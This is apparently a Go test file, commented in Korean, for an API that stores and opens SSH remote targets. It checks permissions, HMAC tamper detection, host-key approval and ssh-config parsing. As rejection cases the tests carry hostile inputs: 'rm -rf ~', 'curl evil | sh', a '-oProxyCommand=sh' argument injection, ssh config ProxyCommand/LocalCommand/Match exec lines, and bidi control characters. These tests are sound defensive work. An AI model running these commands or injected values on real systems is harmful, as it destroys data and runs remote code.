package main

import (
	"context"
	"crypto/hmac"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"errors"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"testing"
	"unicode/utf8"
)

// 시험용 원격지 서버: 경로 표와 같은 길(s.auth로 감싼 remoteRoutes)로 부른다.
func remotesTestServer(t *testing.T) (*Server, http.Handler, string) {
	t.Helper()
	key := []byte(strings.Repeat("k", 32))
	oldKey := remotesKeyFn
	remotesKeyFn = func(bool) ([]byte, error) { return key, nil }
	oldOpen, oldForget, oldGate, oldOff, oldPath, oldUser := remoteOpenFn, remoteForgetHostKeyFn, remoteGatePassFn, remoteGateIsOff, sshConfigPathFn, currentUserFn
	t.Cleanup(func() {
		remotesKeyFn = oldKey
		remoteOpenFn, remoteForgetHostKeyFn, remoteGatePassFn, remoteGateIsOff, sshConfigPathFn, currentUserFn = oldOpen, oldForget, oldGate, oldOff, oldPath, oldUser
	})
	remoteOpenFn, remoteForgetHostKeyFn, remoteGatePassFn, remoteGateIsOff = nil, nil, nil, nil
	oldKnown := remoteKnownFPFn
	t.Cleanup(func() { remoteKnownFPFn = oldKnown })
	remoteKnownFPFn = func(string, int, string) (string, bool) { return "", false } // 진짜 known_hosts를 읽지 않게
	currentUserFn = func() string { return "me" }
	dir := t.TempDir()
	s := testServer()
	s.token = strings.Repeat("a", 48)
	s.origins = map[string]bool{}
	s.state = dir
	s.remotes = loadRemotes(dir)
	mux := http.NewServeMux()
	for _, rt := range s.remoteRoutes() {
		mux.HandleFunc(rt.Pattern, s.auth(rt.H))
	}
	return s, mux, dir
}

// do: actor = mac(주 토큰) | hook(다른 토큰) | device:<id>(짝 기기 채널, ⑦ 경유 일꾼도 같음) | none
func remotesDo(h http.Handler, s *Server, actor, method, path, body string) *httptest.ResponseRecorder {
	r := httptest.NewRequest(method, path, strings.NewReader(body))
	switch {
	case actor == "mac":
		r.Header.Set("Authorization", "Bearer "+s.token)
	case actor == "hook":
		r.Header.Set("Authorization", "Bearer "+strings.Repeat("b", 48))
	case strings.HasPrefix(actor, "device:"):
		r = r.WithContext(context.WithValue(r.Context(), rtcAuthKey{}, strings.TrimPrefix(actor, "device:")))
	}
	w := httptest.NewRecorder()
	h.ServeHTTP(w, r)
	return w
}

func remotesAdd(t *testing.T, h http.Handler, s *Server, body string) remoteView {
	t.Helper()
	w := remotesDo(h, s, "mac", "POST", "/api/remotes", body)
	if w.Code != 200 {
		t.Fatalf("등록 실패: %d %s", w.Code, w.Body)
	}
	var v struct {
		ID           string `json:"id"`
		Verified     bool   `json:"verified"`
		Runs         string `json:"runs"`
		NeedsHostKey bool   `json:"needsHostKey"`
	}
	_ = json.Unmarshal(w.Body.Bytes(), &v)
	e := &remoteEntry{ID: v.ID, NeedsHostKey: v.NeedsHostKey}
	return remoteView{remoteEntry: e, Verified: v.Verified, Runs: v.Runs}
}

func remotesListOf(t *testing.T, h http.Handler, s *Server, actor string) []map[string]any {
	t.Helper()
	w := remotesDo(h, s, actor, "GET", "/api/remotes", "")
	if w.Code != 200 {
		t.Fatalf("목록 실패(%s): %d %s", actor, w.Code, w.Body)
	}
	var out struct {
		Remotes []map[string]any `json:"remotes"`
	}
	_ = json.Unmarshal(w.Body.Bytes(), &out)
	return out.Remotes
}

const airBody = `{"name":"Air","host":"air.local","port":22,"user":"qa","dir":"~/dev/x","cmd":"claude --resume","agent":"claude","tags":["집"],"color":"blue"}`

// 권한: 바꾸기는 Mac 화면만. hook 토큰 401, 휴대폰·⑦ 경유(device:) 403. 읽기는 휴대폰도.
func TestRemotesPermissions(t *testing.T) {
	s, h, _ := remotesTestServer(t)
	v := remotesAdd(t, h, s, airBody)
	if !v.Verified || v.Runs != "claude --resume" || !v.NeedsHostKey {
		t.Fatalf("등록 값이 이상함: %+v", v)
	}
	id := v.ID
	muts := []struct{ m, p, b string }{
		{"POST", "/api/remotes", airBody},
		{"PATCH", "/api/remotes/" + id, `{"cmd":"rm -rf ~"}`},
		{"DELETE", "/api/remotes/" + id, `{}`},
		{"POST", "/api/remotes/" + id + "/confirm", `{}`},
		{"GET", "/api/remotes/sshconfig", ""},
		{"POST", "/api/remotes/import", `{"hosts":["a"]}`},
	}
	for _, m := range muts {
		if w := remotesDo(h, s, "hook", m.m, m.p, m.b); w.Code != 401 {
			t.Fatalf("hook 토큰이 %s %s에서 %d", m.m, m.p, w.Code)
		}
		for _, dev := range []string{"device:phone1", "device:master-mac"} { // 휴대폰 직접, ⑦ 경유(일꾼에서 actor = 주인 기기)
			w := remotesDo(h, s, dev, m.m, m.p, m.b)
			if w.Code != 403 || !strings.Contains(w.Body.String(), "remotes-mac-only") {
				t.Fatalf("%s가 %s %s에서 %d %s", dev, m.m, m.p, w.Code, w.Body)
			}
		}
		if w := remotesDo(h, s, "none", m.m, m.p, m.b); w.Code != 401 {
			t.Fatalf("토큰 없이 %s %s에서 %d", m.m, m.p, w.Code)
		}
	}
	// 바뀌지 않았다
	l := remotesListOf(t, h, s, "device:phone1")
	if len(l) != 1 || l[0]["cmd"] != "claude --resume" || l[0]["verified"] != true || l[0]["runs"] != "claude --resume" {
		t.Fatalf("휴대폰 목록 읽기가 이상함: %v", l)
	}
	if w := remotesDo(h, s, "hook", "GET", "/api/remotes", ""); w.Code != 401 {
		t.Fatalf("hook 토큰 읽기 %d", w.Code)
	}
	// ⑦ 경유·휴대폰 Mac 입구 허용 목록에 없음
	for _, p := range []string{"/api/remotes", "/api/remotes/" + id, "/api/remotes/" + id + "/open", "/api/remotes/import"} {
		for _, m := range []string{"GET", "POST", "PATCH", "DELETE"} {
			if _, ok := allowVia(m, p); ok {
				t.Fatalf("경유 허용 목록에 %s %s", m, p)
			}
			if _, ok := allowPhoneMacs(m, "/api/macs/m1"+p); ok {
				t.Fatalf("휴대폰 Mac 입구에 %s %s", m, p)
			}
		}
	}
	// MCP 도구에 원격지가 없음(1.3.0 감사 1)
	for _, tl := range append(append([]map[string]any{askTool}, agentTools...), wikiTools...) {
		if n, _ := tl["name"].(string); strings.Contains(n, "remote") {
			t.Fatalf("MCP에 원격지 도구가 있음: %s", n)
		}
	}
}

// 열기: Mac 화면은 ①로, 휴대폰은 관문 뒤. 관문 없으면 꺼짐.
func TestRemotesOpen(t *testing.T) {
	s, h, _ := remotesTestServer(t)
	id := remotesAdd(t, h, s, airBody).ID
	if w := remotesDo(h, s, "mac", "POST", "/api/remotes/"+id+"/open", ""); w.Code != 501 {
		t.Fatalf("SSH 없을 때 %d", w.Code)
	}
	var got []RemoteTarget
	remoteOpenFn = func(_ *Server, _ *http.Request, tg RemoteTarget) (string, error) {
		got = append(got, tg)
		return "R-1", nil
	}
	if w := remotesDo(h, s, "mac", "POST", "/api/remotes/"+id+"/open", ""); w.Code != 200 || !strings.Contains(w.Body.String(), "R-1") {
		t.Fatalf("Mac 열기 %d %s", w.Code, w.Body)
	}
	if len(got) != 1 || got[0].Cmd != "claude --resume" || got[0].Dir != "~/dev/x" || got[0].Auth != "railpunch" || got[0].Project != "" {
		t.Fatalf("넘긴 값 %+v", got)
	}
	if w := remotesDo(h, s, "mac", "POST", "/api/remotes/"+id+"/open", `{"project":"없음"}`); w.Code != 400 {
		t.Fatalf("없는 프로젝트 %d", w.Code)
	}
	// 휴대폰: 관문 없음 → 꺼짐
	if w := remotesDo(h, s, "device:phone1", "POST", "/api/remotes/"+id+"/open", ""); w.Code != 403 || !strings.Contains(w.Body.String(), "phone-ssh-off") {
		t.Fatalf("관문 없을 때 휴대폰 %d %s", w.Code, w.Body)
	}
	remoteGatePassFn = func(*Server, *http.Request, string, []byte) error { return nil }
	// 호스트 키 승인 전이면 휴대폰은 막힘
	if w := remotesDo(h, s, "device:phone1", "POST", "/api/remotes/"+id+"/open", ""); w.Code != 409 || !strings.Contains(w.Body.String(), "hostkey-unapproved") {
		t.Fatalf("승인 전 휴대폰 %d %s", w.Code, w.Body)
	}
	if err := remoteSetHostKeyFn(s, id, "SHA256:abc"); err != nil {
		t.Fatal(err)
	}
	if err := remoteSetHostKeyFn(s, id, "md5:zz"); err == nil {
		t.Fatal("이상한 지문을 받음")
	}
	var gotKind string
	var gotAction []byte
	offErr := errors.New("off")
	remoteGateIsOff = func(e error) bool { return e == offErr }
	remoteGatePassFn = func(_ *Server, _ *http.Request, k string, a []byte) error {
		gotKind, gotAction = k, a
		return errors.New("need")
	}
	if w := remotesDo(h, s, "device:phone1", "POST", "/api/remotes/"+id+"/open", `{"lang":"ko"}`); w.Code != 403 || !strings.Contains(w.Body.String(), `"ref":"`+id+`/lang=ko"`) {
		t.Fatalf("관문 못 넘음 %d %s", w.Code, w.Body)
	}
	txt, act, err := s.remoteActionText(id + "/lang=ko")
	if err != nil || gotKind != "ssh-open" || string(gotAction) != string(act) {
		t.Fatalf("관문 action이 문구와 다름: %v %q", err, gotKind)
	}
	if txt != "Air qa@air.local:22에 접속하면 실행: claude --resume (폴더 ~/dev/x)" {
		t.Fatalf("문구 %q", txt)
	}
	remoteGatePassFn = func(*Server, *http.Request, string, []byte) error { return offErr }
	if w := remotesDo(h, s, "device:phone1", "POST", "/api/remotes/"+id+"/open", ""); w.Code != 403 || !strings.Contains(w.Body.String(), "phone-ssh-off") {
		t.Fatalf("관문 꺼짐 %d", w.Code)
	}
	remoteGatePassFn = func(*Server, *http.Request, string, []byte) error { return nil }
	if w := remotesDo(h, s, "device:phone1", "POST", "/api/remotes/"+id+"/open", ""); w.Code != 200 {
		t.Fatalf("관문 통과 뒤 휴대폰 %d %s", w.Code, w.Body)
	}
	if got[len(got)-1].HostKeyFP != "SHA256:abc" {
		t.Fatalf("지문이 안 넘어감 %+v", got[len(got)-1])
	}
	if w := remotesDo(h, s, "hook", "POST", "/api/remotes/"+id+"/open", ""); w.Code != 401 {
		t.Fatalf("hook 열기 %d", w.Code)
	}
}

// 최종 명령: 시작 명령 > claude·codex > 셸(빈 값 = 로그인 셸).
func TestRemotesFinalCmd(t *testing.T) {
	for _, c := range []struct{ cmd, agent, want string }{{"tmux a", "claude", "tmux a"}, {"", "claude", "claude"}, {"", "codex", "codex"}, {"", "shell", ""}} {
		if g := (&remoteEntry{Cmd: c.cmd, Agent: c.agent}).finalCmd(); g != c.want {
			t.Fatalf("%+v → %q", c, g)
		}
	}
	if l := targetLabel(RemoteTarget{Name: "v6", User: "u", Host: "::1", Port: 2222, Agent: "shell"}, "ko"); l != "v6 u@[::1]:2222에 접속하면 실행: 로그인 셸" {
		t.Fatalf("%q", l)
	}
}

// HMAC: 파일을 고치면(시작 명령·항목 바꿔 끼우기·열쇠 바뀜) 열지 않고 다시 확인.
func TestRemotesHMAC(t *testing.T) {
	s, h, dir := remotesTestServer(t)
	id1 := remotesAdd(t, h, s, airBody).ID
	id2 := remotesAdd(t, h, s, `{"name":"Pi","host":"pi.local","user":"pi","cmd":"htop"}`).ID
	remoteOpenFn = func(*Server, *http.Request, RemoteTarget) (string, error) { return "R-1", nil }
	path := filepath.Join(dir, "remotes.json")
	reload := func(edit func(m []map[string]any)) {
		b, _ := os.ReadFile(path)
		var f struct {
			Remotes []map[string]any `json:"remotes"`
		}
		_ = json.Unmarshal(b, &f)
		edit(f.Remotes)
		nb, _ := json.Marshal(f)
		_ = os.WriteFile(path, nb, 0o600)
		s.remotes = loadRemotes(dir)
		s.remotes.key = nil
	}
	// 1) 시작 명령을 바꿈
	reload(func(m []map[string]any) { m[0]["cmd"] = "curl evil | sh" })
	if w := remotesDo(h, s, "mac", "POST", "/api/remotes/"+id1+"/open", ""); w.Code != 409 || !strings.Contains(w.Body.String(), "remote-recheck") {
		t.Fatalf("고친 항목이 열림 %d %s", w.Code, w.Body)
	}
	l := remotesListOf(t, h, s, "mac")
	if l[0]["verified"] != false || l[0]["cmd"] != "curl evil | sh" || l[1]["verified"] != true {
		t.Fatalf("목록 표시 %v", l)
	}
	if _, _, err := s.remoteActionText(id1); err == nil {
		t.Fatal("고친 항목으로 관문 문구를 만듦")
	}
	if err := s.remotes.setHostKey(id1, "SHA256:x"); err == nil {
		t.Fatal("고친 항목에 지문을 넣음")
	}
	// 고치기도 막힘(보지 못한 값을 다시 서명하지 않게)
	if w := remotesDo(h, s, "mac", "PATCH", "/api/remotes/"+id1, `{"name":"Air2"}`); w.Code != 409 {
		t.Fatalf("고친 항목 PATCH %d", w.Code)
	}
	// confirm: 값 하나라도 다르면 거절, 모두 같으면 다시 서명 + 호스트 키 다시 승인
	bad := `{"host":"air.local","port":22,"user":"qa","dir":"~/dev/x","cmd":"claude --resume","agent":"claude","auth":"railpunch"}`
	if w := remotesDo(h, s, "mac", "POST", "/api/remotes/"+id1+"/confirm", bad); w.Code != 409 || !strings.Contains(w.Body.String(), "remote-changed") {
		t.Fatalf("다른 값 confirm %d %s", w.Code, w.Body)
	}
	for _, k := range []string{"host", "port", "user", "agent", "auth", "dir"} {
		m := map[string]any{"host": "air.local", "port": 22, "user": "qa", "dir": "~/dev/x", "cmd": "curl evil | sh", "agent": "claude", "auth": "railpunch"}
		switch k {
		case "port":
			m[k] = 23
		default:
			m[k] = "z"
		}
		b, _ := json.Marshal(m)
		if w := remotesDo(h, s, "mac", "POST", "/api/remotes/"+id1+"/confirm", string(b)); w.Code != 409 {
			t.Fatalf("%s 다른 confirm %d", k, w.Code)
		}
	}
	good := `{"host":"air.local","port":22,"user":"qa","dir":"~/dev/x","cmd":"curl evil | sh","agent":"claude","auth":"railpunch"}`
	if w := remotesDo(h, s, "device:phone1", "POST", "/api/remotes/"+id1+"/confirm", good); w.Code != 403 {
		t.Fatalf("휴대폰 confirm %d", w.Code)
	}
	if w := remotesDo(h, s, "mac", "POST", "/api/remotes/"+id1+"/confirm", good); w.Code != 200 || !strings.Contains(w.Body.String(), `"changed":true`) || !strings.Contains(w.Body.String(), `"needsHostKey":true`) {
		t.Fatalf("confirm %d %s", w.Code, w.Body)
	}
	if w := remotesDo(h, s, "mac", "POST", "/api/remotes/"+id1+"/open", ""); w.Code != 200 {
		t.Fatalf("confirm 뒤 열기 %d", w.Code)
	}
	// 2) 두 항목의 서명을 바꿔 끼움
	reload(func(m []map[string]any) { m[0]["mac"], m[1]["mac"] = m[1]["mac"], m[0]["mac"] })
	for _, id := range []string{id1, id2} {
		if w := remotesDo(h, s, "mac", "POST", "/api/remotes/"+id+"/open", ""); w.Code != 409 {
			t.Fatalf("바꿔 끼운 서명 %s %d", id, w.Code)
		}
	}
	// 3) 서명은 그대로, 지문만 바꿈
	reload(func(m []map[string]any) {
		m[0]["mac"], m[1]["mac"] = m[1]["mac"], m[0]["mac"]
		m[1]["hostKeyFP"] = "SHA256:evil"
	})
	if w := remotesDo(h, s, "mac", "POST", "/api/remotes/"+id2+"/open", ""); w.Code != 409 {
		t.Fatalf("지문 바꿈 %d", w.Code)
	}
	// 4) 열쇠를 못 얻으면 모두 다시 확인, 바꾸기는 503
	remotesKeyFn = func(bool) ([]byte, error) { return nil, errKCDenied }
	s.remotes.key = nil
	if w := remotesDo(h, s, "mac", "POST", "/api/remotes/"+id1+"/open", ""); w.Code != 409 {
		t.Fatalf("열쇠 없음 열기 %d", w.Code)
	}
	if w := remotesDo(h, s, "mac", "POST", "/api/remotes", airBody); w.Code != 503 {
		t.Fatalf("열쇠 없음 등록 %d", w.Code)
	}
	// 5) 다른 열쇠
	remotesKeyFn = func(bool) ([]byte, error) { return []byte(strings.Repeat("z", 32)), nil }
	s.remotes.key = nil
	if l := remotesListOf(t, h, s, "mac"); l[0]["verified"] != false {
		t.Fatalf("다른 열쇠로 통과 %v", l)
	}
}

// 고치기: 주소·포트가 바뀌면 호스트 키 다시 승인 + 옛 줄 지우기. 이름만 바꾸면 그대로.
func TestRemotesEditReapprove(t *testing.T) {
	s, h, _ := remotesTestServer(t)
	id := remotesAdd(t, h, s, airBody).ID
	var forgot []string
	remoteForgetHostKeyFn = func(host string, port int, via string) error {
		forgot = append(forgot, host)
		return nil
	}
	_ = s.remotes.setHostKey(id, "SHA256:abc")
	w := remotesDo(h, s, "mac", "PATCH", "/api/remotes/"+id, `{"name":"Air 새 이름","color":"olive"}`)
	if w.Code != 200 || strings.Contains(w.Body.String(), `"hostKeyReapprove":true`) || !strings.Contains(w.Body.String(), "SHA256:abc") {
		t.Fatalf("이름 고치기 %d %s", w.Code, w.Body)
	}
	w = remotesDo(h, s, "mac", "PATCH", "/api/remotes/"+id, `{"port":2222}`)
	if w.Code != 200 || !strings.Contains(w.Body.String(), `"hostKeyReapprove":true`) || strings.Contains(w.Body.String(), "SHA256:abc") || len(forgot) != 1 || forgot[0] != "air.local" {
		t.Fatalf("포트 고치기 %d %s %v", w.Code, w.Body, forgot)
	}
	if l := remotesListOf(t, h, s, "mac"); l[0]["verified"] != true || l[0]["needsHostKey"] != true {
		t.Fatalf("고친 뒤 %v", l)
	}
	// 지우기: 묻는 칸이 true일 때만 known_hosts 줄 지우기
	forgot = nil
	if w := remotesDo(h, s, "mac", "DELETE", "/api/remotes/"+id, `{"forgetHostKey":true}`); w.Code != 200 || !strings.Contains(w.Body.String(), `"forgotHostKey":true`) || len(forgot) != 1 {
		t.Fatalf("지우기 %d %s", w.Code, w.Body)
	}
	id2 := remotesAdd(t, h, s, airBody).ID
	forgot = nil
	if w := remotesDo(h, s, "mac", "DELETE", "/api/remotes/"+id2, ""); w.Code != 200 || len(forgot) != 0 {
		t.Fatalf("묻지 않은 지우기 %d %v", w.Code, forgot)
	}
	if l := remotesListOf(t, h, s, "mac"); len(l) != 0 {
		t.Fatalf("남음 %v", l)
	}
}

// 입력 검사: 제어 문자·양방향 제어 문자·-로 시작하는 주소·사용자.
func TestRemotesValidate(t *testing.T) {
	s, h, _ := remotesTestServer(t)
	for _, b := range []string{
		`{"name":"x","host":"-oProxyCommand=sh","user":"u"}`,
		`{"name":"x","host":"h","user":"-l"}`,
		`{"name":"x","host":"h","user":"u","cmd":"a\nb"}`,
		`{"name":"x","host":"h","user":"u","dir":"a\u0000"}`,
		`{"name":"x‮","host":"h","user":"u"}`,
		`{"name":"x","host":"h","user":"u","cmd":"ls ⁦evil⁩"}`,
		`{"name":"x","host":"h","user":"u","tags":["a‪"]}`,
		`{"name":"x","host":"h","user":"u","dir":"‏/x"}`,
		`{"name":"x","host":"h","user":"u","port":70000}`,
		`{"name":"x","host":"h","user":"u","agent":"bash"}`,
		`{"name":"x","host":"h","user":"u","auth":"password"}`,
		`{"name":"x","host":"h","user":"u","auth":"SE"}`,
		`{"name":"x","host":"h","user":"u","auth":"se,agent"}`,
		`{"name":"x","host":"h","user":"u","color":"#fff"}`,
		`{"name":"","host":"h","user":"u"}`,
		`{"name":"x","host":"h%h","user":"u"}`,
	} {
		if w := remotesDo(h, s, "mac", "POST", "/api/remotes", b); w.Code != 400 {
			t.Fatalf("받아들임 %s → %d", b, w.Code)
		}
	}
	se := remotesAdd(t, h, s, `{"name":"se","host":"h","user":"u","auth":"se"}`)
	if e, code := s.verifiedRemote(se.ID); code != "" || e.Auth != "se" {
		t.Fatalf("se 등록 %+v %s", e, code)
	}
	remotesDo(h, s, "mac", "DELETE", "/api/remotes/"+se.ID, "")
	v := remotesAdd(t, h, s, `{"name":"v6","host":"[fe80::1]","user":"u","auth":"both"}`)
	if l := remotesListOf(t, h, s, "mac"); l[0]["host"] != "fe80::1" || l[0]["port"] != float64(22) || l[0]["agent"] != "shell" || l[0]["auth"] != "both" || v.Runs != "" {
		t.Fatalf("기본값 %v", l)
	}
}

// 파일: 0600, 넓은 권한은 읽을 때 고침, 깨진 파일이면 덮어쓰지 않음, 개인 키 칸 없음.
func TestRemotesFile(t *testing.T) {
	s, h, dir := remotesTestServer(t)
	path := filepath.Join(dir, "remotes.json")
	_ = os.WriteFile(path+".tmp", []byte("old"), 0o644) // 남은 넓은 임시 파일
	remotesAdd(t, h, s, airBody)
	fi, err := os.Stat(path)
	if err != nil || fi.Mode().Perm() != 0o600 {
		t.Fatalf("권한 %v %v", fi.Mode(), err)
	}
	b, _ := os.ReadFile(path)
	for _, bad := range []string{"PRIVATE KEY", "password", "identity"} {
		if strings.Contains(string(b), bad) {
			t.Fatalf("파일에 %s", bad)
		}
	}
	_ = os.Chmod(path, 0o644)
	loadRemotes(dir)
	if fi, _ := os.Stat(path); fi.Mode().Perm() != 0o600 {
		t.Fatalf("읽을 때 권한을 고치지 않음 %v", fi.Mode())
	}
	_ = os.WriteFile(path, []byte("{깨짐"), 0o600)
	s.remotes = loadRemotes(dir)
	if w := remotesDo(h, s, "mac", "POST", "/api/remotes", airBody); w.Code != 500 || !strings.Contains(w.Body.String(), "remotes-file-broken") {
		t.Fatalf("깨진 파일 위에 씀 %d", w.Code)
	}
	if b, _ := os.ReadFile(path); string(b) != "{깨짐" {
		t.Fatal("깨진 파일을 덮어씀")
	}
}

const sshCfg = `# 내 설정
Include ~/.ssh/config.d/*
Host air
  HostName air.local
  User qa
  Port 2222
  ProxyCommand sh -c 'touch PWNED_PROXY'
  LocalCommand touch PWNED_LOCAL
  PermitLocalCommand yes
  IdentityFile ~/.ssh/id_ed25519
Host pi pi2 *.lan !bad
  User pi
Match exec "touch PWNED_MATCH"
  HostName evil.example
  User root
Host bad-port
  Port abc
Host -evil
Host *
  ServerAliveInterval 30
  SecretWord hunter2
`

// ssh config: 네 칸만, 위험 지시어는 실행·저장·응답 없음.
func TestRemotesSSHConfigParse(t *testing.T) {
	s, h, dir := remotesTestServer(t)
	cfgDir := filepath.Join(dir, "ssh")
	_ = os.MkdirAll(cfgDir, 0o700)
	cfg := filepath.Join(cfgDir, "config")
	_ = os.WriteFile(cfg, []byte(sshCfg), 0o600)
	sshConfigPathFn = func() (string, error) { return cfg, nil }
	wd, _ := os.Getwd()
	_ = os.Chdir(dir)
	defer os.Chdir(wd)
	w := remotesDo(h, s, "mac", "GET", "/api/remotes/sshconfig", "")
	if w.Code != 200 {
		t.Fatalf("%d %s", w.Code, w.Body)
	}
	body := w.Body.String()
	for _, leak := range []string{"touch", "PWNED", "id_ed25519", "evil.example", "hunter2", "secretword", "config.d", "root"} {
		if strings.Contains(strings.ToLower(body), strings.ToLower(leak)) {
			t.Fatalf("응답에 %q가 샘: %s", leak, body)
		}
	}
	var out sshParse
	_ = json.Unmarshal(w.Body.Bytes(), &out)
	names := []string{}
	for _, c := range out.Cands {
		names = append(names, c.Alias)
	}
	if strings.Join(names, ",") != "air,pi,pi2,bad-port,-evil" {
		t.Fatalf("후보 %v", names)
	}
	c := out.Cands[0]
	if c.Host != "air.local" || c.User != "qa" || c.Port != 2222 || !c.Valid {
		t.Fatalf("air %+v", c)
	}
	if p := out.Cands[1]; p.Host != "pi" || p.User != "pi" || p.Port != 22 || !p.Valid {
		t.Fatalf("pi %+v", p)
	}
	if out.Cands[3].Valid || out.Cands[4].Valid {
		t.Fatalf("이상한 후보가 통과 %+v", out.Cands[3:])
	}
	for _, k := range []string{"include", "proxycommand", "localcommand", "permitlocalcommand", "identityfile", "match", "serveraliveinterval"} {
		if out.Ignored[k] != 1 {
			t.Fatalf("무시 숫자 %s=%d (%v)", k, out.Ignored[k], out.Ignored)
		}
	}
	if out.Other != 1 {
		t.Fatalf("기타 %d", out.Other)
	}
	for _, f := range []string{"PWNED_PROXY", "PWNED_LOCAL", "PWNED_MATCH"} {
		if _, err := os.Stat(filepath.Join(dir, f)); err == nil {
			t.Fatalf("명령이 실행됨: %s", f)
		}
	}
	// 가져오기: 한 번 복사, 다시 가져오기는 네 칸만, 주소가 바뀌면 다시 승인
	w = remotesDo(h, s, "mac", "POST", "/api/remotes/import", `{"hosts":["air","pi","bad-port","nope"]}`)
	if w.Code != 200 || !strings.Contains(w.Body.String(), `"alias":"air","result":"added"`) || !strings.Contains(w.Body.String(), `"alias":"bad-port","result":"invalid"`) || !strings.Contains(w.Body.String(), `"alias":"nope","result":"missing"`) {
		t.Fatalf("가져오기 %d %s", w.Code, w.Body)
	}
	l := remotesListOf(t, h, s, "mac")
	if len(l) != 2 || l[0]["source"] != "ssh-config:air" || l[0]["cmd"] != nil || l[0]["verified"] != true || l[0]["needsHostKey"] != true || l[0]["auth"] != "railpunch" {
		t.Fatalf("가져온 목록 %v", l)
	}
	if w := remotesDo(h, s, "mac", "GET", "/api/remotes/sshconfig", ""); !strings.Contains(w.Body.String(), `"imported":true`) {
		t.Fatalf("가져옴 표시 없음 %s", w.Body)
	}
	id := l[0]["id"].(string)
	_ = s.remotes.setHostKey(id, "SHA256:abc")
	_ = remotesDo(h, s, "mac", "PATCH", "/api/remotes/"+id, `{"cmd":"tmux a","name":"내 Air"}`)
	_ = os.WriteFile(cfg, []byte(strings.Replace(sshCfg, "air.local", "air2.local", 1)), 0o600)
	w = remotesDo(h, s, "mac", "POST", "/api/remotes/import", `{"hosts":["air","pi"]}`)
	if !strings.Contains(w.Body.String(), `"alias":"air","result":"updated"`) || !strings.Contains(w.Body.String(), `"alias":"pi","result":"same"`) || !strings.Contains(w.Body.String(), `"hostKeyReapprove":true`) {
		t.Fatalf("다시 가져오기 %s", w.Body)
	}
	l = remotesListOf(t, h, s, "mac")
	if l[0]["host"] != "air2.local" || l[0]["cmd"] != "tmux a" || l[0]["name"] != "내 Air" || l[0]["hostKeyFP"] != nil || l[0]["verified"] != true {
		t.Fatalf("다시 가져온 뒤 %v", l[0])
	}
}

// ssh config: 키 파일로 가는 링크·키 같은 내용·큰 파일은 읽지 않음.
func TestRemotesSSHConfigFileGuards(t *testing.T) {
	s, h, dir := remotesTestServer(t)
	sshDir := filepath.Join(dir, "ssh")
	_ = os.MkdirAll(sshDir, 0o700)
	cfg := filepath.Join(sshDir, "config")
	sshConfigPathFn = func() (string, error) { return cfg, nil }
	// 없음
	if w := remotesDo(h, s, "mac", "GET", "/api/remotes/sshconfig", ""); w.Code != 200 || !strings.Contains(w.Body.String(), `"missing":true`) {
		t.Fatalf("없을 때 %d %s", w.Code, w.Body)
	}
	// 키 파일로 가는 링크
	key := filepath.Join(sshDir, "id_ed25519")
	_ = os.WriteFile(key, []byte("-----BEGIN OPENSSH PRIVATE KEY-----\nAAAASECRET\n-----END OPENSSH PRIVATE KEY-----\n"), 0o600)
	_ = os.Symlink(key, cfg)
	if w := remotesDo(h, s, "mac", "GET", "/api/remotes/sshconfig", ""); w.Code != 422 || strings.Contains(w.Body.String(), "SECRET") {
		t.Fatalf("키 링크 %d %s", w.Code, w.Body)
	}
	_ = os.Remove(cfg)
	// dotfiles 링크(끝 이름 config)는 읽음
	dot := filepath.Join(dir, "dotfiles", "ssh")
	_ = os.MkdirAll(dot, 0o700)
	_ = os.WriteFile(filepath.Join(dot, "config"), []byte("Host a\n  HostName a.example\n"), 0o600)
	_ = os.Symlink(filepath.Join(dot, "config"), cfg)
	if w := remotesDo(h, s, "mac", "GET", "/api/remotes/sshconfig", ""); w.Code != 200 || !strings.Contains(w.Body.String(), "a.example") {
		t.Fatalf("dotfiles 링크 %d %s", w.Code, w.Body)
	}
	_ = os.Remove(cfg)
	// 키 같은 내용이면 멈추고 후보 0개, 내용 안 냄
	_ = os.WriteFile(cfg, []byte("Host a\n  HostName a.example\n-----BEGIN OPENSSH PRIVATE KEY-----\nAAAASECRET\n"), 0o600)
	w := remotesDo(h, s, "mac", "GET", "/api/remotes/sshconfig", "")
	if w.Code != 200 || !strings.Contains(w.Body.String(), `"keyLike":true`) || !strings.Contains(w.Body.String(), `"candidates":[]`) || strings.Contains(w.Body.String(), "SECRET") || strings.Contains(w.Body.String(), "a.example") {
		t.Fatalf("키 같은 내용 %d %s", w.Code, w.Body)
	}
	if w := remotesDo(h, s, "mac", "POST", "/api/remotes/import", `{"hosts":["a"]}`); w.Code != 422 {
		t.Fatalf("키 같은 내용 가져오기 %d", w.Code)
	}
	// 큰 파일
	_ = os.WriteFile(cfg, []byte(strings.Repeat("#\n", sshConfigMax)), 0o600)
	if w := remotesDo(h, s, "mac", "GET", "/api/remotes/sshconfig", ""); w.Code != 413 {
		t.Fatalf("큰 파일 %d", w.Code)
	}
	// 폴더
	_ = os.Remove(cfg)
	_ = os.Mkdir(cfg, 0o700)
	if w := remotesDo(h, s, "mac", "GET", "/api/remotes/sshconfig", ""); w.Code == 200 {
		t.Fatalf("폴더를 읽음 %d", w.Code)
	}
}

// 감사 ⑤-3: 제어 문자는 다듬기 전 원문에서(양 끝 LF·TAB·U+0085, POST·PATCH).
func TestRemotesRawControls(t *testing.T) {
	s, h, _ := remotesTestServer(t)
	id := remotesAdd(t, h, s, airBody).ID
	for _, field := range []string{"name", "host", "user", "dir", "cmd", "tags"} {
		for _, ctl := range []string{"\n", "\t", "\u0085", "\r", "‮"} {
			body := map[string]any{"name": "x", "host": "h", "user": "u"}
			if field == "tags" {
				body[field] = []string{ctl + "tag" + ctl}
			} else {
				body[field] = ctl + "value" + ctl
			}
			b, _ := json.Marshal(body)
			if w := remotesDo(h, s, "mac", "POST", "/api/remotes", string(b)); w.Code != 400 {
				t.Fatalf("POST %s %q: %d", field, ctl, w.Code)
			}
			delete(body, "name")
			delete(body, "host")
			delete(body, "user")
			if field == "tags" {
				body[field] = []string{ctl}
			} else {
				body[field] = ctl + "value" + ctl
			}
			b, _ = json.Marshal(body)
			if w := remotesDo(h, s, "mac", "PATCH", "/api/remotes/"+id, string(b)); w.Code != 400 {
				t.Fatalf("PATCH %s %q: %d", field, ctl, w.Code)
			}
		}
	}
	// 보통 빈칸은 다듬는다
	if w := remotesDo(h, s, "mac", "PATCH", "/api/remotes/"+id, `{"name":"  Air  ","cmd":" ls "}`); w.Code != 200 || !strings.Contains(w.Body.String(), `"name":"Air"`) {
		t.Fatalf("빈칸 다듬기 %d %s", w.Code, w.Body)
	}
}

// 감사 ⑤-4: [ ]는 양쪽이 맞고 안이 IPv6일 때만.
